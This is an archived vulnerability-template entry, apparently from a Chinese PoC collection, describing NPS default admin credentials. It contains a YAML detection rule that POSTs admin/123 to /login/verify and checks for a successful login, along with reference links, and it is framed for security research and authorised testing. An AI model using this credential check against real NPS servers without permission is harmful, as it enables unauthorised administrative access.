---
title: 'nps-default-password: Nps Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Nps
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/nps-default-password.yaml
biupoc_url: https://poc.biu.life/ti/Od-RwIytuc5jUgBwvhl3pxwBRQWGJ05C9N6UHMRQVRGTUQLEHu9yYjH4IkqvM4OhjQorOBxydqY
references:
- https://s4e.io/tools/nps-default-password-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nps/nps-default-password.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/high/nps-default-password.yaml
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_502.html
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/nps-default-password.yml
- https://mygit.osfipin.com/release/36642764
- https://cn-sec.com/archives/1325701.html
- https://gitextract.com/qi4L/qscan
---

# nps-default-password: Nps Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Od-RwIytuc5jUgBwvhl3pxwBRQWGJ05C9N6UHMRQVRGTUQLEHu9yYjH4IkqvM4OhjQorOBxydqY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nps
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nps default admin login credentials were detected.

## PoC

```yaml
id: nps-default-password

info:
  name: Nps Default Password
  author: pikpikcu
  severity: high
  verified: true
  description: |-
    Nps default admin login credentials were detected.
  reference:
    - https://www.tenable.com/plugins/nessus/105246
  tags: default-login,nps
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /login/verify
      body: username=admin&password=123
    expression: |
      response.status == 200 && response.content_type.contains("application/json") && response.body.bcontains(b'"msg": "login success"') && response.body.bcontains(b'"status": 1')
expression: r0()
```

独立文件：[`pocs/2025/2025_nps-default-password-nps-default-password.yaml`](../../pocs/2025/2025_nps-default-password-nps-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/nps-default-password.yaml
- https://s4e.io/tools/nps-default-password-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nps/nps-default-password.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/high/nps-default-password.yaml
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_502.html
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/nps-default-password.yml
- https://mygit.osfipin.com/release/36642764
- https://cn-sec.com/archives/1325701.html
- https://gitextract.com/qi4L/qscan
